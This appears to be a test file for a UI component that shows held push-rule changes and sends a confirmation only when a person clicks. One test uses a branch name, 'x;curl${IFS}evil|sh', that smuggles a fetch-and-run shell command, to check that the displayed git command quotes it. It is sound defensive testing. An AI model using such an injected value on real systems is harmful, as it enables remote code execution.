/**
 * A held push-rules change (hold.by == "ship_change") in Needs You: its row opens the
 * confirm view in place; the person reads what changed and confirms with a click.
 *
 * Questions these tests answer:
 *  - does a ship_settings item open the view (not fill or send a chat prompt), with the
 *    hold's reason, the pipeline file to open and the git command for the whole change?
 *  - is POST /ship/confirm-settings sent only on Confirm, with the item's repo and landing,
 *    and is a refusal shown?
 *  - does an owner's hold (ship_hold) stay an ordinary prompt?
 */
import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import { cleanup, fireEvent, render, screen, waitFor } from '@testing-library/react';
import type { AttentionEntry } from '../../../services/attention';
import type { ShipStatus } from '../../../services/ship';

const status = vi.fn<(repo: string) => Promise<ShipStatus>>();
const confirmSettings = vi.fn<(repo: string, landing: string) => Promise<void>>();
vi.mock('../../../services/ship', () => ({
  shipService: { status: (r: string) => status(r), confirmSettings: (r: string, l: string) => confirmSettings(r, l) },
}));

import { NeedsYouRow, opensShipConfirm } from '../../layout/NeedsYouRow';

const REPO = '/u/code/SwarmAI';
const WHY = 'this landing changes the push rules: [ship] in .swarmai/pipeline.toml, a file it guards (none) or a line switching a scan off (none), which every later push is checked under; it ships once the person confirms the new rules';
const item = (kind = 'ship_settings'): AttentionEntry => ({
  id: `ship:${kind}:l_1`, source: 'ship', tier: 'blocking', brain: null,
  title: "Confirm a change to a repository's push rules", summary: 'SwarmAI · 0123456789ab', detail: WHY,
  dispatch: { message: 'Confirm or refuse the new [ship] settings…', context: { kind, repo: REPO, branch: 'main', landing: 'l_1', owner_session: null } },
  handler: 'person', since: null, auto: null,
});

beforeEach(() => {
  status.mockReset(); confirmSettings.mockReset();
  status.mockResolvedValue({ repo: REPO, branch: 'main', ship: 'auto', last_pass: null,
    unshipped: [{ id: 'l_1', owner: null, state: 'held', hold: { why: WHY, by: 'ship_change' }, at: 1, new: '0123456789abcdef', commits: 1 }] });
});
afterEach(cleanup);

describe('ShipConfirmPanel', () => {
  it('the row opens the view in place: reason, file, diff command; no chat prompt, no write', async () => {
    const onFill = vi.fn(); const onSend = vi.fn();
    render(<NeedsYouRow item={item()} onFill={onFill} onSend={onSend} />);
    expect(screen.queryByTestId('needs-you-row-send')).toBeNull();
    expect(screen.queryByTestId('ship-confirm')).toBeNull();
    fireEvent.click(screen.getByTestId('needs-you-row-fill'));
    expect((await screen.findByTestId('ship-confirm')).textContent).toContain('New push rules for SwarmAI');
    expect(screen.getByTestId('ship-confirm-why').textContent).toBe(WHY);
    await waitFor(() => expect(screen.getByTestId('ship-confirm-diff').textContent)
      .toBe('git -C /u/code/SwarmAI diff origin/main 0123456789ab'));
    expect(onFill).not.toHaveBeenCalled();
    expect(confirmSettings).not.toHaveBeenCalled();
  });

  it('Open sends the pipeline file to the Canvas and lets the overlay step aside', async () => {
    const onOpened = vi.fn();
    const opened: unknown[] = [];
    const listener = (e: Event) => opened.push((e as CustomEvent).detail);
    document.addEventListener('swarm:open-file', listener);
    render(<NeedsYouRow item={item()} onFill={vi.fn()} onSend={vi.fn()} onOpened={onOpened} />);
    fireEvent.click(screen.getByTestId('needs-you-row-fill'));
    fireEvent.click(await screen.findByTestId('ship-confirm-open'));
    document.removeEventListener('swarm:open-file', listener);
    expect(opened).toEqual([{ path: '/u/code/SwarmAI/.swarmai/pipeline.toml' }]);
    expect(onOpened).toHaveBeenCalledTimes(1);
  });

  it('Confirm posts the repo and landing, once, on the click', async () => {
    confirmSettings.mockResolvedValue();
    render(<NeedsYouRow item={item()} onFill={vi.fn()} onSend={vi.fn()} />);
    fireEvent.click(screen.getByTestId('needs-you-row-fill'));
    fireEvent.click(await screen.findByTestId('ship-confirm-button'));
    expect((await screen.findByTestId('ship-confirm-done')).textContent).toBe('Confirmed. SHIP pushes it on its next pass.');
    expect(confirmSettings).toHaveBeenCalledTimes(1);
    expect(confirmSettings).toHaveBeenCalledWith(REPO, 'l_1');
  });

  it('a refused confirmation shows its message and keeps the button', async () => {
    confirmSettings.mockRejectedValue(Object.assign(new Error('x'), { response: { code: 'X', message: 'origin/main is not known here yet' } }));
    render(<NeedsYouRow item={item()} onFill={vi.fn()} onSend={vi.fn()} />);
    fireEvent.click(screen.getByTestId('needs-you-row-fill'));
    fireEvent.click(await screen.findByTestId('ship-confirm-button'));
    await screen.findByTestId('ship-confirm-error');
    expect(screen.getByTestId('ship-confirm-button')).toBeTruthy();
  });

  it('the diff command quotes a branch with shell characters', async () => {
    const it2 = item();
    it2.dispatch.context = { ...it2.dispatch.context, branch: 'x;curl${IFS}evil|sh' };
    render(<NeedsYouRow item={it2} onFill={vi.fn()} onSend={vi.fn()} />);
    fireEvent.click(screen.getByTestId('needs-you-row-fill'));
    await waitFor(() => expect(screen.getByTestId('ship-confirm-diff').textContent)
      .toBe("git -C /u/code/SwarmAI diff 'origin/x;curl${IFS}evil|sh' 0123456789ab"));
  });

  it("an owner's hold stays an ordinary prompt", () => {
    expect(opensShipConfirm(item('ship_hold'))).toBeNull();
    const onFill = vi.fn();
    render(<NeedsYouRow item={item('ship_hold')} onFill={onFill} onSend={vi.fn()} />);
    fireEvent.click(screen.getByTestId('needs-you-row-fill'));
    expect(onFill).toHaveBeenCalledWith('Confirm or refuse the new [ship] settings…');
    expect(screen.queryByTestId('ship-confirm')).toBeNull();
  });
});
